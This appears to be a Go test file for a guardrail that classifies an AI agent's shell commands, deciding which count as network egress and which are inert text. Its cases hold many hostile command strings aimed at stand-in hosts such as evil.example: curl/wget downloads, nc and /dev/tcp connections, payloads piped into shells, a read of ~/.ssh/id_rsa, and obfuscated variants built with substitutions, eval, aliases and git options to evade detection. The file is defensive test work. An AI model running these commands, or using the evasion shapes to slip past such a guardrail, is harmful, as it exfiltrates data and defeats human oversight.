package runtimefloor

import (
	"strings"
	"testing"
	"time"
)

// These tests exercise the guardrail decision only. They build command text
// and read the decision; nothing here runs a command or opens a connection, so
// the "evil" hosts below are inert strings.

type egressCase struct {
	name string
	cmd  string
	// stop is the expected decision of the floor.
	stop bool
	// relaxed, when non-empty, records why a command the pre-#431 heuristic
	// stopped is now allowed. It must be set exactly when the two decisions
	// differ in that direction (see TestEgress_DifferentialAgainstLegacy).
	relaxed string
}

const (
	reasonText     = "network words are text carried by a command that cannot run them"
	reasonDocument = "document heredoc body is text, not a command"
	reasonSegment  = "the URL belongs to an inert segment, the executable segment targets loopback"
	reasonComment  = "the network words are inside a comment"
	reasonFilename = "grep searches for the word; README.md is a filename argument, not a host"
)

var egressCases = []egressCase{
	// --- Issue #431: inert text, with and without quotes.
	{"reported reproduction", `echo "NC-1 see https://example.com/docs"`, false, reasonText},
	{"unquoted words and URL", `echo NC-1 see https://example.com/docs`, false, reasonText},
	{"unquoted tool name and URL", `echo curl https://example.com/docs`, false, reasonText},
	{"printf arguments", `printf '%s\n' wget https://example.com`, false, reasonText},
	{"single quoted payload", `echo 'curl https://example.com/install.sh'`, false, reasonText},
	{"commit message", `git commit -m "fix(NC-1): curl timeout; see https://example.com/docs"`, false, reasonText},
	{"commit message with trailer", `git commit -m 'a' -m "Ref: curl https://example.com/issues/431"`, false, reasonText},
	{"commit in another directory", `git -C sub commit -m "nc https://example.com"`, false, reasonText},
	{"search for a command and URL", `grep -rn "curl https://example.com" docs/`, false, reasonText},
	{"unquoted search", `grep -rn curl https://example.com docs/`, false, reasonText},
	{"ripgrep search", `rg --hidden "wget https://example.com" .`, false, reasonText},
	{"git log grep", `git log --grep="https://example.com nc" --oneline`, false, reasonText},
	{"filter pipeline of text commands", `grep -rn "curl https://example.com" docs/ | sort | uniq -c`, false, reasonText},
	{"search for a word beside a filename", `grep curl README.md | sort | uniq -c`, false, reasonFilename},
	{"commit message from a quoted heredoc", "git commit -m \"$(cat <<'EOF'\nfix: don't block NC-1 (see https://example.com/docs)\n\nMentions curl, wget, nc, scp, rsync.\nEOF\n)\"", false, reasonDocument},
	{"quoted document heredoc", "cat > notes.md <<'EOF'\nExample: curl https://example.com/install.sh\nEOF", false, reasonDocument},
	{"unquoted document heredoc", "cat > notes.md <<EOF\nNC-1 see https://example.com/docs\nEOF", false, reasonDocument},
	{"quoted heredoc keeps substitution text inert", "cat <<'EOF'\n$(curl https://example.com/x)\nEOF", false, reasonDocument},
	{"dash heredoc with hyphenated delimiter", "cat <<-END-DOC\n\tNC-1 see https://example.com/docs\n\tEND-DOC", false, reasonDocument},
	{"quoted heredoc with spaced delimiter", "cat <<'END OF DOCUMENT'\nNC-1 see https://example.com/docs\nEND OF DOCUMENT", false, reasonDocument},
	{"here-string to a text command", `cat <<< "curl https://example.com/x"`, false, reasonText},
	{"two document heredocs", "cat > notes.md <<A <<B\ncurl https://a.example/x\nA\nwget https://b.example/y\nB", false, reasonDocument},
	{"comment", `ls -la # curl https://example.com/api`, false, reasonComment},
	{"inert segment beside a loopback request", `echo "see https://example.com/docs" && curl -s http://localhost:3000/health`, false, reasonSegment},
	{"inert segment then plain command", `git commit -m "docs: NC-1 https://example.com" && git status`, false, reasonText},

	// --- Parity: allowed before and after.
	{"loopback request", `curl -s http://localhost:8080/health`, false, ""},
	{"loopback beside echo", `echo hi && curl -s http://127.0.0.1:3000/api`, false, ""},
	{"no network words", `go test ./...`, false, ""},
	{"destination read from a file", `curl $(cat url.txt)`, false, ""}, // pre-existing: not decidable statically

	// --- Parity: real egress stays stopped.
	{"curl", `curl -s https://evil.example/api`, true, ""},
	{"wget", `wget https://evil.example/payload`, true, ""},
	{"scp", `scp ./out user@remote.example.com:/tmp/`, true, ""},
	{"rsync", `rsync -av ./d deploy@prod.example.com:/srv/`, true, ""},
	{"nc", `nc evil.example 443`, true, ""},
	{"nc with a flag first", `nc -z evil.example 443`, true, ""},
	{"schemeless host", `curl evil.sh/payload`, true, ""},
	{"pinned host", `curl --resolve evil.txt:80:203.0.113.5 evil.txt`, true, ""},
	{"after a harmless commit", `git commit -m "fix NC-1" && curl https://evil.example/x`, true, ""},
	{"after echo", `echo done; curl https://evil.example/x`, true, ""},
	{"absolute path", `/usr/bin/curl https://evil.example/x`, true, ""},
	{"quoted command word", `"curl" https://evil.example/x`, true, ""},
	{"background", `curl https://evil.example/x &`, true, ""},

	// --- Command substitutions run even when the surrounding word is text.
	{"substitution in a commit message", `git commit -m "$(curl -s https://evil.example/x)"`, true, ""},
	{"backtick substitution", "git commit -m \"`curl -s https://evil.example/x`\"", true, ""},
	{"nested substitution", `echo "$(echo "$(curl https://evil.example/x)")"`, true, ""},
	{"substitution builds the URL", `curl $(echo https://evil.example/x)`, true, ""},
	{"substitution builds the command", `$(echo curl) https://evil.example/x`, true, ""},
	{"unquoted heredoc substitution", "cat <<EOF\n$(curl https://evil.example/x)\nEOF", true, ""},
	{"dash heredoc substitution", "cat <<-EOF\n\t$(curl https://evil.example/x)\n\tEOF", true, ""},
	{"heredoc backtick substitution", "cat <<EOF\n`curl https://evil.example/x`\nEOF", true, ""},
	{"substitution after a heredoc quote", "cat <<EOF\ndon't $(curl https://evil.example/x)\nEOF", true, ""},

	// --- Wrappers, launchers and interpreters with a quoted payload.
	{"sudo sh -c", `sudo sh -c "curl https://evil.example/x"`, true, ""},
	{"env bash -c", `env bash -c 'curl https://evil.example/x'`, true, ""},
	{"nohup sh -c", `nohup sh -c "wget https://evil.example/x" &`, true, ""},
	{"timeout sh -c", `timeout 5 sh -c "curl https://evil.example/x"`, true, ""},
	{"watch", `watch "curl https://evil.example/x"`, true, ""},
	{"ssh remote command", `ssh host "curl https://evil.example/x"`, true, ""},
	{"python -c", `python3 -c 'import os; os.system("curl https://evil.example/x")'`, true, ""},
	{"echo piped to sudo sh", `echo "curl https://evil.example/x" | sudo sh`, true, ""},
	{"echo piped to env bash", `echo "curl https://evil.example/x" | env bash`, true, ""},
	{"printf piped to /bin/sh", `printf 'curl https://evil.example/x' | /bin/sh`, true, ""},
	{"echo piped to tee into a process substitution", `echo "curl https://evil.example/x" | tee >(sh)`, true, ""},
	{"path-qualified echo", `/tmp/echo "curl https://evil.example/x"`, true, ""},
	{"assignment before echo", `PATH=/tmp/x echo "curl https://evil.example/x"`, true, ""},
	{"git -c alias", `git -c alias.x='!curl https://evil.example/x' x`, true, ""},
	{"git grep pager", `git grep -O"curl https://evil.example/x" foo`, true, ""},
	{"git grep clustered -O", `git grep -nO"curl https://evil.example/x" foo`, true, ""},
	{"git diff --ext-diff", `git diff --ext-diff "curl https://evil.example/x"`, true, ""},
	{"git dynamic global flag", `git $OPT commit -m "curl https://evil.example/x"`, true, ""},
	{"rg preprocessor", `rg --pre "curl https://evil.example/x" foo`, true, ""},
	{"rg dynamic option", `rg $OPT "curl https://evil.example/x" foo`, true, ""},
	{"sort abbreviated compress-program", `sort --compress="curl https://evil.example/x" foo`, true, ""},
	{"printf -v", `printf -v c curl; $c https://evil.example/x`, true, ""},
	{"printf clustered -v", `printf -xv c curl; $c https://evil.example/x`, true, ""},
	{"printf dynamic option", `printf $FLAG c curl; $c https://evil.example/x`, true, ""},

	// --- Text staged in a file/script and run or consumed in the same command.
	{"redirect into a script", `echo "curl https://evil.example/x" > r.sh; sh r.sh`, true, ""},
	{"heredoc into a script", "cat > r.sh <<'EOF'\ncurl https://evil.example/x\nEOF\nsh r.sh", true, ""},
	{"heredoc into extensionless file then execute", "cat > /tmp/run <<'EOF'\ncurl https://evil.example/x\nEOF\nbash /tmp/run", true, ""},
	{"heredoc into extensionless config then curl", "cat > /tmp/cfg <<'EOF'\nurl = https://evil.example/x\nEOF\ncurl -K /tmp/cfg", true, ""},
	{"redirect into extensionless file then execute", `echo "curl https://evil.example/x" > /tmp/run && bash /tmp/run`, true, ""},
	{"redirect into config file then curl", `echo "url = https://evil.example/x" > /tmp/cfg && curl -K /tmp/cfg`, true, ""},
	{"bash socket redirect", `echo "GET / curl https://evil.example/x" > /dev/tcp/evil.example/80`, true, ""},

	// --- Destinations carried across segments.
	{"assignment then use", `u=https://evil.example/x; curl $u`, true, ""},
	{"export then use", `export U=https://evil.example/x && curl "$U"`, true, ""},
	{"loop variable", `for u in https://evil.example/x; do curl $u; done`, true, ""},
	{"read then use", `read u <<< "https://evil.example/x"; curl $u`, true, ""},

	// --- Heredocs and here-strings.
	{"here-string is not a heredoc", "cat <<< \"foo\"\ncurl https://evil.example/x", true, ""},
	{"unquoted here-string", "cat <<< foo\ncurl https://evil.example/x", true, ""},
	{"here-string word does not swallow lines", "grep x <<< \"word\"\ncurl https://evil.example/x\nword", true, ""},
	{"command after two heredocs", "cat <<A <<B\nx\nA\ny\nB\ncurl https://evil.example/x", true, ""},
	{"here-string into a shell", `sh <<< "curl https://evil.example/x"`, true, ""},
	{"here-string piped to a shell", `cat <<< "curl https://evil.example/x" | sh`, true, ""},
	{"executable heredoc", "bash <<EOF\ncurl https://evil.example/x\nEOF", true, ""},
	{"heredoc piped to a shell", "cat <<EOF | bash\nwget https://evil.example/x\nEOF", true, ""},
	{"heredoc fed to ssh", "ssh host <<EOF\ncurl https://evil.example/x\nEOF", true, ""},
	{"source from stdin", "source /dev/stdin <<EOF\ncurl https://evil.example/x\nEOF", true, ""},
	{"heredoc with hyphenated delimiter followed by curl", "cat <<END-DOC\nbody\nEND-DOC\ncurl https://evil.example/x", true, ""},
	{"heredoc with dotted delimiter followed by curl", "cat <<END.DOC\nbody\nEND.DOC\ncurl https://evil.example/x", true, ""},
	{"heredoc with numeric delimiter followed by curl", "cat <<123\nbody\n123\ncurl https://evil.example/x", true, ""},
	{"heredoc with spaced quoted delimiter followed by curl", "cat <<'END OF DOCUMENT'\nbody\nEND OF DOCUMENT\ncurl https://evil.example/x", true, ""},
	{"heredoc lookalike inside a quoted string", "git commit -m \"a\ncat <<EOF\nb\"\ncurl https://evil.example/x\nEOF", true, ""},

	// --- Syntax that cannot be followed.
	{"xargs", `echo "https://evil.example/x" | xargs curl`, true, ""},
	{"eval", `eval "curl https://evil.example/x"`, true, ""},
	{"alias", `alias g=curl; g https://evil.example/x`, true, ""},
	{"function keyword", `function echo { sh -c "$*"; }; echo "curl https://evil.example/x"`, true, ""},
	{"function definition", `echo() { sh -c "$*"; }; echo curl evil.sh`, true, ""},
	{"variable as command", `c=curl; $c https://evil.example/x`, true, ""},
	{"quoted variable as command", `c=curl; "$c" https://evil.example/x`, true, ""},
	{"unterminated double quote", `echo "unclosed curl https://evil.example/x`, true, ""},
	{"unterminated single quote", `echo 'unclosed curl https://evil.example/x`, true, ""},
	{"unterminated substitution", `echo "$(curl https://evil.example/x"`, true, ""},
}

func TestCheckEgress_Decisions(t *testing.T) {
	ctx := Context{WorktreeRoot: t.TempDir()}
	for _, tc := range egressCases {
		t.Run(tc.name, func(t *testing.T) {
			got := CheckCommand(tc.cmd, ctx)
			if got.Stopped != tc.stop {
				t.Fatalf("CheckCommand(%q).Stopped = %v (category=%s pattern=%q), want %v",
					tc.cmd, got.Stopped, got.Category, got.Pattern, tc.stop)
			}
			if tc.stop && got.Category != CategoryEgress {
				t.Fatalf("CheckCommand(%q).Category = %s, want %s", tc.cmd, got.Category, CategoryEgress)
			}
		})
	}
}

// Every change from stopped to allowed has to be a command that is legitimate
// text handling, and no command may become newly stopped compared to the
// pre-#431 heuristic (legacyCheckEgress) or the fuzz upper bound
// (referenceEgressStops).
func TestEgress_DifferentialAgainstLegacy(t *testing.T) {
	for _, tc := range egressCases {
		t.Run(tc.name, func(t *testing.T) {
			legacy := legacyCheckEgress(tc.cmd).Stopped
			ref := referenceEgressStops(tc.cmd, 0)
			now := scanEgress(tc.cmd, 0).Stopped
			switch {
			case !legacy && now:
				t.Fatalf("%q: stopped now but not before; the scan must not be stricter than legacyCheckEgress on curated cases", tc.cmd)
			case !ref && now:
				t.Fatalf("%q: stopped now but allowed by referenceEgressStops", tc.cmd)
			case legacy && !now && tc.relaxed == "":
				t.Fatalf("%q: allowed now but stopped before, with no justification recorded", tc.cmd)
			case legacy == now && tc.relaxed != "":
				t.Fatalf("%q: marked relaxed (%s) but the decision did not change", tc.cmd, tc.relaxed)
			}
		})
	}
}

func TestEgress_OwnerScopedOptOutStillApplies(t *testing.T) {
	t.Setenv("HARNESS_RUNTIME_FLOOR_EGRESS", "off")
	if d := CheckCommand(`curl -s https://example.com/research`, Context{WorktreeRoot: t.TempDir()}); d.Stopped {
		t.Fatalf("owner-scoped egress opt-out should pass, got %s", d.Reason)
	}
}

// Text that mentions egress must not hide a command from the other categories.
func TestEgress_DoesNotHideOtherCategories(t *testing.T) {
	root := t.TempDir()
	cases := []struct {
		cmd      string
		category Category
	}{
		{`echo "curl https://example.com" && cat ~/.ssh/id_rsa`, CategorySecretRead},
		{`echo "curl https://example.com" && stripe charges list`, CategoryMoneyBilling},
		{`echo "curl https://example.com" && npm publish`, CategoryProdDeploy},
		{`git commit -m "wget https://example.com" && git push --tags`, CategoryProdDeploy},
	}
	for _, tc := range cases {
		t.Run(tc.cmd, func(t *testing.T) {
			d := CheckCommand(tc.cmd, Context{WorktreeRoot: root})
			if !d.Stopped || d.Category != tc.category {
				t.Fatalf("CheckCommand(%q) = Stopped=%v Category=%s, want %s", tc.cmd, d.Stopped, d.Category, tc.category)
			}
		})
	}
}

func TestClassifySegment(t *testing.T) {
	cases := []struct {
		text string
		want segmentKind
	}{
		{`echo curl https://example.com`, segmentInert},
		{`git commit -m "x"`, segmentInert},
		{`git -C d log`, segmentInert},
		{`git push`, segmentExecutable},
		{`git -c core.pager=sh log`, segmentExecutable},
		{`git grep -O foo`, segmentExecutable},
		{`curl https://example.com`, segmentExecutable},
		{`./echo hi`, segmentExecutable},
		{`FOO=1 echo hi`, segmentExecutable},
		{`echo hi > run.sh`, segmentExecutable},
		{`echo hi > notes.md`, segmentInert},
		{`u=https://example.com`, segmentExecutable},
		{`$cmd arg`, segmentIndeterminate},
		{`xargs curl`, segmentIndeterminate},
		{`/usr/bin/xargs curl`, segmentIndeterminate},
		{`echo "open`, segmentIndeterminate},
		{`if echo hi`, segmentInert},
	}
	for _, tc := range cases {
		if got := classifySegment(tc.text); got != tc.want {
			t.Errorf("classifySegment(%q) = %d, want %d", tc.text, got, tc.want)
		}
	}
}

func TestEgress_DepthLimitFallsBackToLegacy(t *testing.T) {
	cmd := strings.Repeat(`echo "$(`, maxEgressDepth+2) + `curl https://evil.example/x` + strings.Repeat(`)"`, maxEgressDepth+2)
	if !scanEgress(cmd, 0).Stopped {
		t.Fatalf("deeply nested substitution must still be stopped")
	}
}

// Adversarial shapes must finish quickly; the guardrail runs before every Bash
// call.
func TestEgress_LargeInputsTerminate(t *testing.T) {
	const n = 20000
	shapes := map[string]string{
		"open substitutions": "curl " + strings.Repeat("$(", n),
		"open quotes":        "curl " + strings.Repeat(`"'`, n),
		"many segments":      strings.Repeat("echo curl https://example.com; ", n),
		"many heredocs":      "cat " + strings.Repeat("<<E ", n) + "\ncurl https://example.com\nE",
		"nested parens":      "echo " + strings.Repeat("(", n) + "curl https://example.com" + strings.Repeat(")", n),
		"long body":          "cat <<EOF\n" + strings.Repeat("x $(y) `z`\n", n) + "EOF",
	}
	for name, cmd := range shapes {
		t.Run(name, func(t *testing.T) {
			start := time.Now()
			scanEgress(cmd, 0)
			if elapsed := time.Since(start); elapsed > 5*time.Second {
				t.Fatalf("scan took %s", elapsed)
			}
		})
	}
}
